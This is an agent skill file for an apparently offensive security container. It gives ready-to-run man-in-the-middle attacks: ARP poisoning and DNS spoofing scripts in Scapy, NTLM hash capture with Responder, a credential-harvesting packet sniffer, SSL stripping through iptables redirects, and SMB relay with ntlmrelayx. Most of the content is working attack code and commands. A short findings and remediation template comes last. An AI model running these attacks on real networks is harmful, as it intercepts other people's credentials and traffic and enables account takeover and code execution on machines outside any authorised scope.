---
name: network-mitm
description: "Invoke this skill when positioned on the same L2 network segment as targets. Performs ARP poisoning, DNS spoofing, SSL stripping, NTLM capture via Responder integration, and traffic interception. Use for internal network MITM to capture credentials in transit."
---

# network-mitm: Layer 2/3 man-in-the-middle attacks

## Prerequisites

- Artex container on same network segment as targets (or via pivot)
- IP forwarding enabled
- Root access in container

## Attack map

```
ARP poison → all victim traffic flows through us
  ├── NTLM challenges → Responder (capture hashes)
  ├── HTTP creds → SSLstrip/Bettercap
  ├── DNS queries → DNS spoof (redirect to our server)
  └── Cleartext protocols (FTP, Telnet, SMTP) → capture directly
```

## A. ARP poisoning (manual via Scapy)

```python
#!/usr/bin/env python3
"""arp-poison.py — ARP cache poison victim ↔ gateway"""
import sys, time, threading
try:
    from scapy.all import ARP, Ether, sendp, get_if_hwaddr, getmacbyip, conf
except ImportError:
    print("pip install scapy"); sys.exit(1)

VICTIM_IP  = sys.argv[1] if len(sys.argv) > 1 else "10.0.0.5"
GATEWAY_IP = sys.argv[2] if len(sys.argv) > 2 else "10.0.0.1"
IFACE      = sys.argv[3] if len(sys.argv) > 3 else "eth0"

def get_mac(ip):
    ans = ARP(pdst=ip)
    result = __import__('scapy.all', fromlist=['sr1']).sr1(ans, timeout=2, verbose=0)
    return result.hwsrc if result else None

VICTIM_MAC  = get_mac(VICTIM_IP)
GATEWAY_MAC = get_mac(GATEWAY_IP)
MY_MAC      = get_if_hwaddr(IFACE)

print(f"[*] Victim:  {VICTIM_IP} ({VICTIM_MAC})")
print(f"[*] Gateway: {GATEWAY_IP} ({GATEWAY_MAC})")
print(f"[*] Me:      {MY_MAC}")

# Enable IP forwarding
import os
os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")

def poison():
    # Tell victim: gateway MAC = our MAC
    pkt_v = Ether(dst=VICTIM_MAC)  / ARP(op=2, pdst=VICTIM_IP,  hwdst=VICTIM_MAC,  psrc=GATEWAY_IP, hwsrc=MY_MAC)
    # Tell gateway: victim MAC = our MAC
    pkt_g = Ether(dst=GATEWAY_MAC) / ARP(op=2, pdst=GATEWAY_IP, hwdst=GATEWAY_MAC, psrc=VICTIM_IP,  hwsrc=MY_MAC)
    
    print(f"[*] Poisoning... Ctrl+C to stop and restore")
    try:
        while True:
            sendp([pkt_v, pkt_g], iface=IFACE, verbose=0)
            time.sleep(2)
    except KeyboardInterrupt:
        print("\n[*] Restoring ARP tables...")
        restore_v = Ether(dst=VICTIM_MAC)  / ARP(op=2, pdst=VICTIM_IP,  psrc=GATEWAY_IP, hwsrc=GATEWAY_MAC)
        restore_g = Ether(dst=GATEWAY_MAC) / ARP(op=2, pdst=GATEWAY_IP, psrc=VICTIM_IP,  hwsrc=VICTIM_MAC)
        sendp([restore_v, restore_g]*5, iface=IFACE, verbose=0)
        print("[*] Restored")

poison()
```

```bash
# Run ARP poison
python3 /workspace/mitm/arp-poison.py VICTIM_IP GATEWAY_IP eth0 &
POISON_PID=$!
echo "[*] ARP poisoning PID: $POISON_PID"
```

## B. DNS spoofing (redirect victims to our IP)

```python
#!/usr/bin/env python3
"""dns-spoof.py — spoof DNS responses for specific domains"""
try:
    from scapy.all import *
except ImportError:
    import os; os.system("pip install scapy -q"); from scapy.all import *

MY_IP = "ARTEX_IP"   # our IP to redirect victims to
IFACE = "eth0"

# Domains to spoof
SPOOF_MAP = {
    "targetcorp.com":     MY_IP,
    "login.internal":     MY_IP,
    "mail.targetcorp.com": MY_IP,
    # catch-all: spoof everything
    "*": MY_IP,
}

def dns_spoof(pkt):
    if DNS in pkt and pkt[DNS].qr == 0:  # DNS query
        qname = pkt[DNS].qd.qname.decode().rstrip('.')
        spoof_ip = SPOOF_MAP.get(qname) or SPOOF_MAP.get("*")
        if not spoof_ip: return
        
        print(f"[*] Spoofing DNS: {qname} → {spoof_ip}")
        
        response = (
            IP(dst=pkt[IP].src, src=pkt[IP].dst) /
            UDP(dport=pkt[UDP].sport, sport=53) /
            DNS(
                id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                an=DNSRR(rrname=pkt[DNS].qd.qname, ttl=10, rdata=spoof_ip)
            )
        )
        send(response, verbose=0, iface=IFACE)

print(f"[*] DNS spoofing on {IFACE} — redirecting to {MY_IP}")
sniff(filter="udp port 53", prn=dns_spoof, iface=IFACE, store=0)
```

```bash
# Run DNS spoof (after ARP poison is active)
python3 /workspace/mitm/dns-spoof.py &
```

## C. NTLM capture via Responder (integrate with responder skill)

```bash
# After ARP poisoning, run Responder to capture NTLM hashes
# (Responder poisons LLMNR/NBT-NS — works even without ARP MITM on same subnet)
docker exec artex-artex-1 bash -c "
responder -I eth0 -wPv --lm 2>/dev/null | \
  grep -E 'NTLMv2|NTLMv1|hash' | tee /workspace/mitm/ntlm-hashes.txt
" &

# Monitor for captured hashes
watch -n 2 'cat /workspace/mitm/ntlm-hashes.txt 2>/dev/null | tail -20'
```

## D. Traffic interception (capture cleartext)

```python
#!/usr/bin/env python3
"""traffic-intercept.py — capture credentials from cleartext protocols"""
try:
    from scapy.all import sniff, TCP, Raw, IP
except ImportError:
    import os; os.system("pip install scapy -q"); from scapy.all import sniff, TCP, Raw, IP

import re, time

CRED_PATTERNS = [
    (re.compile(rb'(?i)(user|login|username|email)\s*[:=]\s*([^\s&\r\n]{3,50})'), "username"),
    (re.compile(rb'(?i)(pass|password|passwd|pwd)\s*[:=]\s*([^\s&\r\n]{3,50})'), "password"),
    (re.compile(rb'Authorization:\s*(Basic|Bearer|Digest)\s+([^\r\n]{10,100})'), "auth_header"),
    (re.compile(rb'USER\s+([^\r\n]{3,50})'), "ftp_user"),
    (re.compile(rb'PASS\s+([^\r\n]{3,50})'), "ftp_pass"),
]

PORTS = [21,25,80,110,143,8080,8443,3306]  # FTP,SMTP,HTTP,POP3,IMAP,alt-HTTP,MySQL

def inspect(pkt):
    if TCP not in pkt or Raw not in pkt: return
    if pkt[TCP].dport not in PORTS and pkt[TCP].sport not in PORTS: return
    
    data = bytes(pkt[Raw])
    src = pkt[IP].src
    dst = pkt[IP].dst
    
    for pattern, label in CRED_PATTERNS:
        for m in pattern.finditer(data):
            found = m.group(2).decode(errors='replace')
            print(f"[!!!] {label}: {found}")
            print(f"      {src} → {dst}:{pkt[TCP].dport}")
            with open("/workspace/mitm/captured-creds.txt", "a") as f:
                f.write(f"{time.strftime('%H:%M:%S')} {label}: {found} ({src}→{dst})\n")

print("[*] Sniffing cleartext protocols... (requires ARP poison active)")
sniff(filter=f"tcp port {' or tcp port '.join(map(str,PORTS))}",
      prn=inspect, store=0)
```

## E. SSL stripping (downgrade HTTPS → HTTP)

```bash
# Install sslstrip if not present
pip install sslstrip -q 2>/dev/null

# Step 1: redirect HTTPS traffic to sslstrip port
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 8080
iptables -t nat -A PREROUTING -p tcp --dport 80  -j REDIRECT --to-port 8080

# Step 2: run sslstrip
python3 -m sslstrip -l 8080 -w /workspace/mitm/sslstrip.log &

# Step 3: monitor for captured creds
tail -f /workspace/mitm/sslstrip.log | grep -E "(pass|user|login|token)"

# Cleanup
# iptables -t nat -F
```

## F. SMB relay via MITM

```bash
# 1. ARP poison victim → all traffic through us
# 2. Redirect SMB (port 445) to our relay
iptables -t nat -A PREROUTING -p tcp --dport 445 -j REDIRECT --to-port 4450

# 3. Run ntlmrelayx
python3 -m impacket.examples.ntlmrelayx \
  -tf /workspace/net/no-signing.txt \
  -smb2support \
  -i \
  --port 4450 \
  2>&1 | tee /workspace/mitm/relay.log &

# 4. When victim authenticates to any SMB share:
#    → their NTLM challenge is relayed to target → code exec or hash capture
```

## G. Cleanup

```bash
# Stop ARP poison
kill $POISON_PID 2>/dev/null

# Restore iptables
iptables -t nat -F

# Restore IP forwarding
echo 0 > /proc/sys/net/ipv4/ip_forward

echo "[*] MITM stopped, ARP restored"
```

## Findings to report

```
MITM ATTACK RESULTS
===================
Duration: X minutes
Hosts poisoned: VICTIM_IP → GATEWAY_IP

Captured:
- NTLM hashes: X (see /workspace/mitm/ntlm-hashes.txt)
- Cleartext credentials: X (see /workspace/mitm/captured-creds.txt)
- Cookies/tokens: X (see /workspace/mitm/sslstrip.log)

Impact: Network allows ARP spoofing → credentials interceptable by any LAN attacker
Severity: HIGH (internal network) / CRITICAL (if sensitive creds captured)
CWE: CWE-319 (Cleartext Transmission), CWE-924 (Improper Enforcement of Message Integrity)
Remediation: Enable 802.1X, Dynamic ARP Inspection (DAI), HSTS preloading, SMB signing
```
